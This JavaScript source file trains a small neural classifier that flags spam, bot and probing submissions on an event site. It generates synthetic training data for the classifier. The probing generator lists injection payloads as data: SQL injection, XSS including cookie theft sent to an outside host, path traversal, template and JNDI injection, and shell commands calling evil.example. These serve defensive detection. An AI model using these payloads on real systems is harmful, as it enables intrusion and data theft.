const crypto = require('crypto');
const { H1, H2, LABELS, features, predict } = require('./score');
async function train(examples, { epochs = 25, detail = true, onEpoch, maxFeatures = 8000 } = {}) {
  if (!examples.length || LABELS.some(l => examples.filter(e => e.label === l).length < 5)) examples = [...examples, ...generate(2000)];
  const df = new Map(), count = [0,0,0,0];
  const feats = e => Object.entries(features(e)).filter(([k]) => detail || !k.startsWith('part '));
  for (const e of examples) { count[LABELS.indexOf(e.label)]++; for (const [k] of feats(e)) df.set(k, (df.get(k)||0)+1); }
  if (count.some(c => c < 5)) throw new Error('Need at least 5 training examples of each label. Have: ' + LABELS.map((l,i)=>l+' '+count[i]));
  const names = [...df].filter(([k,n]) => n >= 3 || !/^(text|part) /.test(k)).sort((a,b) => b[1]-a[1]).slice(0,maxFeatures).map(x => x[0]);
  const id = new Map(names.map((k,i) => [k,i]));
  const X = examples.flatMap(e => { const f = feats(e).filter(([k]) => id.has(k)); return Array(e.verified ? 5 : 1).fill({ y: LABELS.indexOf(e.label), i: f.map(x => id.get(x[0])*H1), v: f.map(x => x[1]) }); });
  const rand = (n, fan) => Float64Array.from({ length: n }, () => (Math.random()*2-1) * Math.sqrt(3/fan));
  const W = rand(names.length*H1, H1), b1 = new Float64Array(H1).fill(0.1), w2 = rand(H1*H2, H1/2), b2 = new Float64Array(H2).fill(0.1), w3 = rand(H2*4, H2), b3 = new Float64Array(4);
  const a1 = new Float64Array(H1), a2 = new Float64Array(H2), o = new Float64Array(4), d1 = new Float64Array(H1), d2 = new Float64Array(H2);
  let seen = 0;
  for (let ep = 0; ep < epochs; ep++) {
    onEpoch?.(ep + 1, epochs);
    const lr = 0.05 / (1 + ep*0.1);
    for (let i = X.length-1; i > 0; i--) { const j = Math.random()*(i+1)|0; [X[i],X[j]] = [X[j],X[i]]; }
    for (const x of X) {
      if (++seen % 200 === 0) await new Promise(setImmediate); // keeps the site responsive
      // forward
      a1.set(b1);
      for (let k = 0; k < x.i.length; k++) for (let h = 0; h < H1; h++) a1[h] += W[x.i[k]+h]*x.v[k];
      for (let h = 0; h < H1; h++) if (a1[h] < 0) a1[h] = 0;
      a2.set(b2);
      for (let h = 0; h < H1; h++) if (a1[h]) for (let m = 0; m < H2; m++) a2[m] += a1[h]*w2[h*H2+m];
      for (let m = 0; m < H2; m++) if (a2[m] < 0) a2[m] = 0;
      o.set(b3);
      for (let m = 0; m < H2; m++) for (let c = 0; c < 4; c++) o[c] += a2[m]*w3[m*4+c];
      // backward
      const max = Math.max(...o); let total = 0;
      for (let c = 0; c < 4; c++) total += o[c] = Math.exp(o[c]-max);
      for (let c = 0; c < 4; c++) o[c] = o[c]/total - (c === x.y);
      const step = lr * Math.min(5, examples.length / (4*count[x.y]));
      for (let m = 0; m < H2; m++) { let g = 0; if (a2[m]) for (let c = 0; c < 4; c++) g += o[c]*w3[m*4+c]; d2[m] = g; }
      for (let h = 0; h < H1; h++) { let g = 0; if (a1[h]) for (let m = 0; m < H2; m++) g += d2[m]*w2[h*H2+m]; d1[h] = g; }
      for (let m = 0; m < H2; m++) for (let c = 0; c < 4; c++) w3[m*4+c] -= step*o[c]*a2[m];
      for (let c = 0; c < 4; c++) b3[c] -= step*o[c];
      for (let h = 0; h < H1; h++) for (let m = 0; m < H2; m++) w2[h*H2+m] -= step*d2[m]*a1[h];
      for (let m = 0; m < H2; m++) b2[m] -= step*d2[m];
      for (let h = 0; h < H1; h++) b1[h] -= step*d1[h];
      for (let k = 0; k < x.i.length; k++) for (let h = 0; h < H1; h++) { const at = x.i[k]+h; W[at] -= step*(d1[h]*x.v[k] + 0.0001*W[at]); }
    }
  }
  const round = a => Array.from(a, n => +n.toFixed(4));
  return { format: 2, labels: LABELS, params: names.length*H1 + H1 + H1*H2 + H2 + H2*4 + 4,
    f: Object.fromEntries(names.map((k,i) => [k, round(W.subarray(i*H1, (i+1)*H1))])), b1: round(b1), w2: round(w2), b2: round(b2), w3: round(w3), b3: round(b3) };
}
function evaluate(model, tests, feats = tests.map(features)) {
  const m = { total: tests.length, attacks: 0, missed: 0, real: 0, wronglyFlagged: 0 };
  for (const [i,t] of tests.entries()) {
    const flagged = predict(model, t, feats[i], false).action !== 'allow';
    if (t.label === 'normal') { m.real++; m.wronglyFlagged += flagged; } else { m.attacks++; m.missed += !flagged; }
  }
  return m;
}
const pick = a => a[Math.random()*a.length|0], int = (a,b) => a + (Math.random()*(b-a+1)|0);
const EV = ['birthday party','book club','wedding reception','team offsite','yoga class','food drive','board game night','graduation dinner','hike','baby shower','study group','open mic'];
const PL = ['the library','Reid Park','my place','Cafe Luna','the community hall','room 204','Sam\'s backyard','downtown'];
const ADJ = ['casual','annual','surprise','monthly','small','big','quiet','family','first ever','rescheduled'];
const EXTRA = ['Bring snacks.','RSVP by Friday.','Kids welcome!','Parking is limited.','Cant wait to see u all','Potluck style.','Text me at 520-555-0143.','Details at https://maps.example.com/venue','Venimos todos, gracias!',''];
const SPAM = ['Earn ${n} a day from home, click','FREE crypto giveaway, claim {n} coins at','Cheap meds, {n}% off, order at','Hot singles near you, join','You won a ${n} gift card, verify at','Hi all, lovely event. I also help people grow savings, see','Great post! Our agency boosts followers, {n} packages at','Limited loan approval up to ${n}, apply'];
const host = () => 'https://' + pick(['win','best','promo','my','get','go']) + '-' + pick(['deal','cash','offer','bonus','link']) + int(1,999) + pick(['.xyz','.top','.info','.com']);
const nice = () => `${pick(ADJ)} ${pick(EV)} at ${pick(PL)} ${pick(['Saturday','Sunday','Friday night','next week','on the '+int(2,28)+'th'])}. ${pick(EXTRA)}`;
function session(steps, gap) { let t = 0; return steps.map(([method,path,status]) => ({ t: t += gap(), method, path, status })); }
const human = () => int(900,20000);
const ok = () => { const id = int(1,9999); return pick([
  [['GET','/events',200],['GET','/events/new',200],['POST','/api/events',201],['GET','/events/'+id,200]],
  [['GET','/events/'+id,200],['POST',`/api/events/${id}/rsvp`,201]],
  [['GET','/login',200],['POST','/api/login',pick([200,401])],['POST','/api/login',200],['GET','/events',200]],
  [['GET','/events',200],['GET','/events/'+id,pick([200,200,404])],['GET','/profile',200]] ]); };
const FIRST = ['Maya','Liam','Priya','Jose','José','Wei','Xu','Fatima','Grace','Omar','Ana','Kofi','Yuki','Siobhan','Dmitri','Aaliyah','Ben','Ng','Zsofia','Krzysztof','Mohammed','Chloe','Ravi','Tomás','Ingrid','Bo','Sam','Jordan','Aakash','Mei'];
const LAST = ['Patel','Garcia','Nguyen','Smith',"O'Brien",'Kim','Okafor','Haddad','Rossi','Ivanova','Schmidt','Li','Przybylski','Lopez','Brown','Yamamoto','Singh','Ahmed','Wright','Ng','Dubois','Kowalski','Mensah','Cruz'];
const DOM = ['gmail.com','gmail.com','gmail.com','yahoo.com','outlook.com','icloud.com','hotmail.com','proton.me','arizona.edu','rutgers.edu','acme-co.com','smithfamily.net'];
const slug = s => s.normalize('NFD').replace(/[^a-zA-Z]/g,'').toLowerCase();
function person() {
  const a = pick(FIRST), b = pick(LAST), name = pick([`${a} ${b}`,`${a} ${b}`,`${a} ${b}`, a, `${a} ${b[0]}.`, `${a} ${b}`.toLowerCase()]);
  const local = pick([slug(a)+'.'+slug(b), slug(a)+slug(b)+int(1,99), slug(a)[0]+slug(b), slug(a)+int(1980,2010), slug(b)+'.'+slug(a), pick(['sunny','coolcat','skater','mrs.k','thegarcias','nightowl'])+int(1,999)]);
  return { name, email: local+'@'+pick(DOM) };
}
const chars = (set,n) => Array.from({length:n},()=>set[Math.random()*set.length|0]).join('');
const gibberish = () => chars('bcdfghjklmnpqrstvwxzaeiou', int(5,11));
function junkPerson() {
  const g = gibberish(), n = int(1,9999);
  return pick([
    () => ({ name: g, email: chars('abcdefghijklmnopqrstuvwxyz0123456789', int(8,14))+'@'+pick(['gmail.com','mailinator.com','yopmail.com','tempmail.io']) }),
    () => ({ name: 'user'+n, email: 'user'+n+'@'+pick(['gmail.com','mailinator.com','example.com']) }),
    () => ({ name: pick(['asdf','qwerty','test test','Test User','aaaa','bot']), email: pick(['asdf','test','qwerty','abc'])+n+'@'+pick(['test.com','example.com','gmail.com']) }),
    () => ({ name: pick(FIRST)+n, email: g+'@'+pick(['guerrillamail.com','trashmail.com','outlook.com']) })
  ])();
}
const rsvpNote = () => pick(['','yes!','coming','+1 see you there','maybe, running late','Can I bring my brother?','So excited, thank you for inviting us','vegetarian please','sorry we cant make it','is there parking?','see https://maps.example.com/venue','text me 520-555-0143']);
const eventBits = () => ({ kind: 'event', title: `${pick(ADJ)} ${pick(EV)}`, text: nice() });
const rsvpBits = () => ({ kind: 'rsvp', title: '', text: rsvpNote() });
const bits = () => pick([eventBits, rsvpBits])();
// Sometimes there is no request history, so the model must also judge fields alone.
const maybe = r => Math.random() < 0.4 ? [] : r;
const SPAM_PLAIN = ['Hi, I help families earn extra income from home. Message me to learn how','We offer cheap SEO and followers for your page, reply for prices','Congratulations you have been selected, claim your reward today','I made a fortune trading, ask me how you can too','Need a loan? Fast approval, no credit check, contact me'];
const scenarios = {
  normal: [
    () => ({ ...person(), ...bits(), requests: maybe(session(ok(), human)) }),
    () => { const e = eventBits(); return { ...person(), ...e, text: e.text.toUpperCase()+'!!!', requests: maybe(session(ok(), human)) }; },
    () => ({ ...person(), ...eventBits(), requests: session(Array.from({length:int(3,12)},()=>['POST','/api/events',201]), () => int(2500,30000)) }), // bulk organiser
    () => { const p = `/api/events/${int(1,999)}/rsvp`; return { ...person(), ...rsvpBits(), requests: session([['POST',p,pick([500,503])],['POST',p,pick([500,503])],['POST',p,201]], () => int(400,4000)) }; }, // flaky phone
    () => ({ name: '', email: person().email, text: '', requests: session([['GET','/login',200],...Array(int(2,4)).fill(['POST','/api/login',401]),['GET','/forgot',200],['POST','/api/forgot',200]], human) })
  ],
  spam: [
    () => ({ ...(Math.random()<0.7 ? person() : junkPerson()), ...bits(), text: `${pick(SPAM).replace('{n}',int(20,9000))} ${host()} ${pick(['now','today','friends','!!!',''])}`, requests: maybe(session(ok(), () => int(500,15000))) }),
    () => ({ ...person(), ...bits(), text: `${pick(['Hello!','Hi all,','Dear friend,',''])} ${pick(SPAM_PLAIN)} ${pick(['','.','!!',String(int(10,999))])}`, requests: maybe(session(ok(), () => int(500,15000))) }),
    () => ({ name: pick(['FREE iPhone','Crypto Profits '+host(),'Best Deals Online','Click my profile']), email: gibberish()+'@'+pick(['gmail.com','win-prize.xyz','offers.top']), ...bits(), requests: maybe(session(ok(), human)) })
  ],
  bot: [
    () => ({ ...junkPerson(), ...bits(), requests: [] }),
    () => { const g = int(80,900), id = int(1,999); return { ...(Math.random()<0.5 ? person() : junkPerson()), ...rsvpBits(), requests: session(Array.from({length:int(10,60)},()=>['POST',`/api/events/${id}/rsvp`,pick([201,201,429])]), () => g+int(0,15)) }; },
    () => ({ ...(Math.random()<0.5 ? person() : junkPerson()), ...eventBits(), requests: session(Array.from({length:int(8,30)},()=>['POST','/api/events',pick([201,429])]), () => int(700,1600)) }),
    () => ({ ...junkPerson(), ...bits(), requests: session([['POST','/api/events',201]], () => int(1,200)) })
  ],
  probing: [
    () => ({ text: '', requests: session(Array.from({length:int(5,25)},()=>['GET',pick(['/.env','/.git/config','/wp-login.php','/admin','/api/admin/users','/phpmyadmin','/backup.zip','/swagger'])+pick(['','?v='+int(1,99)]),pick([404,403,401])]), () => int(50,3000)) }),
    () => { const bad = pick(["' OR 1=1 --",'{"$ne": null}','<script>alert(1)</script>','<img src=x onerror=alert(1)>','../../etc/passwd','x; drop table users','{{7*7}}','${7*7}'])+pick(['',' '+int(1,999)]); const e = { ...person(), ...bits() }; e[pick(['name','text','text',e.kind === 'event' ? 'title' : 'email'])] = bad; return { ...e, requests: maybe(session([['POST','/api/events',pick([201,400])]], () => int(200,6000))) }; },
    () => { const e = { ...junkPerson(), ...bits() }; e.name = pick(['canary','pentest probe','QA Tester','injection test'])+' '+int(1,999); return { ...e, requests: maybe(session(ok(), () => int(50,900))) }; },
    () => { const s = int(100,5000); return { text: '', requests: session(Array.from({length:int(6,30)},(_,i)=>['GET','/api/events/'+(s+i),pick([403,404,200])]), () => int(500,9000)) }; },
    () => ({ email: person().email, text: '', requests: session(Array.from({length:int(10,40)},()=>['POST','/api/login',pick([401,401,429])]), () => int(100,1500)) })
  ]
};
// Sign-ups left by automated security scans: invented people on reserved domains, role names, random tags.
const SCAN_FIRST = ['Ada','Bruno','Celia','Dorian','Elin','Farid','Greta','Hollis','Ines','Jonah','Kira','Lionel','Mina','Noor','Oskar','Priya','Rafe','Selma','Theo','Vera'];
const SCAN_LAST = ['Ashby','Brandt','Corwin','Dunmore','Ellery','Falk','Garner','Holt','Ivers','Jarvis','Keller','Lorne','Marsh','Norrell','Osei','Pryor','Rowan','Sato','Thorne','Voss'];
const AREA = ['Upload','Access','Session','Export','Invite','Vote','Socket','Seat','Cache','Token','Import','Embed','Callback','Roster'];
const tag = () => Math.random().toString(16).slice(2, 2 + int(4,8)).padEnd(4,'0') + int(0,9);
const reserved = () => pick(['example.com','example.org','example.net','mail.test']);
function scanSignup() {
  const area = pick(AREA), t = tag(), first = pick(SCAN_FIRST), last = pick(SCAN_LAST);
  if (Math.random() < 0.5) return { kind: 'event', name: first+' '+last, email: (first+'.'+last+pick(['','.qa','.'+int(1,99)])).toLowerCase()+'@'+reserved(), title: pick([last+' ',last+' Studio ',pick(ADJ)+' ']) + pick(['Dinner','Gala','Reception','Supper','Mixer','Fundraiser']), text: '' };
  const name = pick([area+' '+pick(['Tester','Validator','Organizer'])+' '+t, area+' Org '+pick(['A','B'])+' '+t, area+' Mapper']);
  return { kind: 'event', name, email: name.toLowerCase().replace(/ /g,'.')+'@'+reserved(), title: area+pick([' Test Event',' Lab',' Check Event',' Gate Event'])+' '+pick(['',t]), text: '' };
}
scenarios.bot.push(scanSignup, scanSignup, scanSignup);
// Real people also make throwaway events to try the site, so that alone is not a bot.
scenarios.normal.push(() => ({ ...person(), kind: 'event', title: pick(['Test','test event','Trying this out','My first event']), text: '' }));

// ── Wider variety: many kinds of junk, and real events that look a bit like junk ──
const REAL_TITLE = ['{f}\'s {n}th Birthday','{l} Family Reunion','{f} and {f2}\'s Wedding','Staff {meal}','{team} practice','{team} end of season','{club} meeting','{club} kickoff','Fundraiser for {cause}','{cause} drive','Farewell {meal}','Retirement party','Open mic','Pop up market','Garage sale','Trivia night','Poker night','Game night','Capture the flag practice','Cybersecurity workshop','Intro to SQL','Hack night','Free clinic','Parent evening','Annual meeting','Client appreciation evening','Cookout','BBQ','Potluck','brunch','lan party','movie night','Product demo','Recital','Senior night','yo','hang out'];
const REAL_TEXT = ['Bring a dish to share','Tickets ${n} at the door','Suggested donation ${n}, proceeds go to {cause}','{n}% off everything this Saturday only','${n} prize for the winning team','Free entry, all welcome','No sign up fee, walk ins welcome','Please RSVP by {day}','Register at https://{word}{word2}.org/join','Hotel details at https://hotel.example.com/group','We will cover SQL injection, XSS and how to defend a login page','How to safely drop a table and write SELECT queries','Testing our class projects, come try them','Cash or venmo, everything must go','Doors {n}pm!!!','Lunch provided','Text me at 908-555-{n4}','Limited spots, first class free','Vote on the new budget','Come see what we have been building','Los esperamos a las {n}','Trae algo para compartir','Venez nombreux !','欢迎大家','よろしくお願いします','wear white','bring ur own stuff lol','we continue where we left off','','',''];
const ORGS = ['PTA Board','Admin Team','HR','The Committee','Youth Group','Student Council','Neighborhood Watch','Booster Club','Events Team','Coach {l}','Dr. {l}','Pastor {f}','Aunt {f}','{l} HOA'];
const WORDS = ['river','oak','summit','cedar','harbor','pixel','maple','north','bright','stone','lake','metro','valley','spark'];
const MEAL = ['lunch','dinner','breakfast','holiday party'], TEAM = ['U10 soccer','Varsity tennis','Swim team','Robotics','Debate'], CLUB = ['Chess club','Book club','Coding club','Garden club','Photo club'], CAUSE = ['the food bank','the animal shelter','new uniforms','school supplies','the library'];
const fill = s => s.replace(/\{(\w+)\}/g, (_, k) => ({ f: () => pick(FIRST), f2: () => pick(FIRST), l: () => pick(LAST), n: () => int(2, 80), n4: () => String(int(1000, 9999)), meal: () => pick(MEAL), team: () => pick(TEAM), club: () => pick(CLUB), cause: () => pick(CAUSE), day: () => pick(['Friday','June 3','Sunday']), word: () => pick(WORDS), word2: () => pick(WORDS) })[k]());
const realPerson = () => {
  if (Math.random() < 0.15) { const name = fill(pick(ORGS)); return { name, email: pick(['info','board','hello','admin','office', slug(name).slice(0, 12) || 'team']) + '@' + pick(WORDS) + pick(WORDS) + pick(['.org','.com','.net','.edu','.studio']) }; }
  const p = person(), r = Math.random();
  if (r < 0.2) p.email = p.email.split('@')[0] + '@' + pick(WORDS) + pick(WORDS) + pick(['.org','.com','.net','.co','.k12.nj.us','.family']);
  else if (r < 0.25) p.email = p.email.replace('@', '.test@');            // a surname or habit, not a probe
  else if (r < 0.3) p.name = p.name.split(' ')[0] + ' Test';              // Test is a real surname
  else if (r < 0.38) p.email = pick(['beccaboo','shawn_d','ren','kyleb','lina_','xx','mo_']) + int(1, 2010) + '@' + pick(DOM);
  return p;
};
const realEvent = () => ({ kind: 'event', title: fill(pick(REAL_TITLE)), text: fill(pick(REAL_TEXT)) });

const HOOK = ['I earn ${n} a day working online','Make money from your phone','Guaranteed {n}% weekly returns on crypto','Double your money in a week','Get your brand to page one','Buy {n}k followers cheap','Your ${n} voucher is waiting','You have been selected for a reward','Bad credit ok, instant loan approval','Fix your credit score fast','Replica watches {n}% off','Cheap pills, no prescription needed','{n} free spins and a sign up bonus','Meet singles in your area tonight','Check out my profile for adult content','Part time job, ${n} per task','Forex signals that never lose','Claim your airdrop, connect your wallet','We build websites and rank them for you','Unlock a free gift card'];
const CALL = ['DM me to find out how','message me on telegram','join my whatsapp group','contact on whatsapp +1 555 {n4} {n4}','reply today','apply now','order now','click here','limited time only','ask me how',''];
const JUNKNAME = ['SEO Team','Lucky Winner','Loan Desk','Hot Deals','Crypto Airdrop','Adult Chat','Pharma','Casino','Growth Agency','Reward Center','Trading Mentor','Support Desk'];
const spamEvent = () => {
  const link = Math.random() < 0.4 ? ' ' + (Math.random() < 0.5 ? 'at ' + host() : host().replace('https://', '')) : '';
  const who = Math.random() < 0.6 ? person() : { name: pick(JUNKNAME), email: pick(['sales','claim','promo','apply','win','meet','order','info']) + '@' + pick(WORDS) + '-' + pick(['deal','boost','cash','gift','shop']) + pick(['.xyz','.top','.click','.icu','.com']) };
  return { ...who, kind: pick(['event','event','rsvp']), title: pick(['Hello','Opportunity','Great page','Invest with me','Reward','Work from home','Grow your site','Instant loans', fill(pick(REAL_TITLE))]), text: fill(pick(HOOK)) + pick([', ','. ','! ']) + fill(pick(CALL)) + link };
};

const MASH = ['asdf','qwerty','zxcv','hjkl','dfgh','asdfgh','kjhgfd','dfgdfg','aaaa','zzzz','xxxxx','1234'];
const mash = () => Math.random() < 0.5 ? pick(MASH) : chars('bcdfghjklmnpqrstvwxzq', int(4, 8));
const junkEvent = () => {
  const g = mash(), dom = pick(['gmail.com','mailinator.com','yopmail.com','tempmail.io','guerrillamail.com','trashmail.com','10minutemail.com','test.com']);
  return pick([
    () => ({ name: g, email: g + pick(['', String(int(1, 999999))]) + '@' + pick([dom, g + '.com']), title: pick([g, mash(), '']), text: pick(['', g + g]) }),
    () => { const n = int(100, 99999); return { name: 'user' + n, email: 'user' + n + '@' + dom, title: pick(['event','test','']), text: '' }; },
    () => ({ name: mash(), email: chars('abcdefghijklmnopqrstuvwxyz0123456789', int(8, 14)) + '@' + dom, title: pick([mash(), '']), text: '' }),
    () => { const w = pick(['Load','Probe','Scanner','Agent','Sandbox','Audit','Canary']), t = tag(), name = pick([w + ' ' + pick(['Probe','Tester','Bot','Run']) + ' ' + t, w + ' run', 'Test Bot']); return { name, email: name.toLowerCase().replace(/ /g, '.') + '@' + reserved(), title: pick([w + ' Sandbox ' + t, 'bot test ' + int(1, 999), w.toLowerCase() + ' run', w + ' Lab ' + t]), text: '' }; }
  ])();
};

const sq = () => pick(["'", '"', '']);
const PAYLOAD = [() => sq() + pick([' OR ', ' or ', ' AND ']) + pick(['1=1', "'a'='a", '""="']) + pick([' --', ' #', '']), () => int(1, 9) + "' UNION " + pick(['', 'ALL ']) + 'SELECT ' + pick(['password FROM users', 'NULL,NULL', '@@version']) + '--', () => sq() + '; ' + pick(['DROP TABLE', 'DELETE FROM', 'TRUNCATE']) + ' ' + pick(['users', 'events', 'invites']) + '; --', () => '<script>' + pick(['alert(1)', "fetch('//x.io/'+document.cookie)"]) + '</script>', () => '<' + pick(['img src=x onerror', 'svg onload', 'body onload', 'iframe onload']) + '=alert(' + pick(['1', 'document.domain']) + ')>', () => pick(['../../../../', '..%2f..%2f', '....//....//']) + pick(['etc/passwd', 'etc/shadow', 'windows/win.ini', '.env']), () => '{"' + pick(['$ne', '$gt', '$where', '$regex']) + '": ' + pick(['null', '""', '"sleep(5000)"']) + '}', () => pick(['{{7*7}}', "{{constructor.constructor('return process')()}}", '${7*7}', '<%= 7*7 %>', '#{7*7}', '${jndi:ldap://evil.example/a}']), () => pick(['; ', '| ', '&& ', '$(']) + pick(['cat /etc/passwd', 'id', 'whoami', 'curl evil.example', 'sleep 10']), () => 'javascript:' + pick(['alert(1)', 'void(0)'])];
const probeEvent = () => { const e = { ...realPerson(), ...realEvent() }; e[pick(['name','title','text','text'])] = pick(PAYLOAD)(); return e; };

const later = (list, fn, times) => { for (let i = 0; i < times; i++) list.push(() => ({ ...fn(), requests: maybe(session(ok(), () => int(500, 15000))) })); };
later(scenarios.normal, () => ({ ...realPerson(), ...realEvent() }), 14);
later(scenarios.spam, spamEvent, 6);
later(scenarios.bot, junkEvent, 10);
later(scenarios.bot, scanSignup, 8);
later(scenarios.probing, probeEvent, 8);

// RSVPs: most are tiny, chatty or blank, and some ask questions or include a link or number.
const R_OPEN = ['','','yes','Yes!','yep','sure','omg yes','coming','we are in','lol ok','maybe','sadly no','nope','cannot make it','so excited','thank you','gracias','merci','好的','はい','see you then','count me in'];
const R_MORE = ['','','','+{k}','bringing {k} kids','my partner is coming too','me and the family','I am vegan','nut allergy, sorry to be a pain','gluten free please','running a bit late','out of town that week','can I pay at the door?','do you want me to bring anything?','where do I park?','what time should we arrive?','is it ok to bring a dog?','my number is 732-555-{n4}','here is the song list https://docs.google.com/{word}','I can help set up, sign up sheet: https://forms.gle/{word}{n4}','we need a high chair','wheelchair access needed','happy birthday!!!','congrats to you both','miss you all'];
const realRsvp = () => ({ ...realPerson(), kind: 'rsvp', title: '', text: [pick(R_OPEN), fill(pick(R_MORE).replace('{k}', String(int(1, 4)))), Math.random() < 0.2 ? fill(pick(R_MORE).replace('{k}', '2')) : ''].filter(Boolean).join(pick([', ', '. ', ' '])) + pick(['', '', '!', '!!!', ' :)']) });
later(scenarios.normal, realRsvp, 20);

function fingerprint(e) {
  const clean = s => String(s||'').toLowerCase().replace(/\s+/g,' ').trim();
  const req = (e.requests||[]).map((r,i,a) => [r.method, r.path, r.status, i ? Math.round(Math.log2(r.t-a[i-1].t+1)*2) : 0]);
  return crypto.createHash('sha1').update(JSON.stringify([e.kind||'', clean(e.name), clean(e.email), clean(e.title), clean(e.text), req])).digest('hex');
}
function generate(n) {
  const seen = new Map();
  for (let i = 0; i < n*3 && seen.size < n; i++) {
    const label = LABELS[i % 4], e = { ...pick(scenarios[label])(), label };
    seen.set(fingerprint(e), e);
  }
  return [...seen].map(([hash,e]) => ({ ...e, hash }));
}
module.exports = { train, evaluate, generate, fingerprint };
